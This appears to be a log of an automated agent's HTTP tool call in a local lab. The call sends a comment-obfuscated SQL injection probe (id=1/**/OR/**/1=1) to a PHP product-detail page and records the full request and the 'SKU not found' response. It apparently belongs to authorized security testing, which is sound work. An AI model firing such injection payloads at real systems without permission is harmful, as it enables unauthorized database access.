# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: detail_sqli_numeric_probe
- **Call ID**: 3Kuj5NwywrPTSGoBOmU6meHp2N2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1/**/OR/**/1=1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (227 bytes):
GET /sku_product_detail.php?id=1%2F%2A%2A%2FOR%2F%2A%2A%2F1%3D1 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 173ns, connect: 424.57µs, server: 16.052785ms, total: 16.925487ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:227] saved to /home/djx/yakit-projects/temp/http-request-3944404653.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-3553289629.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:49:22 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
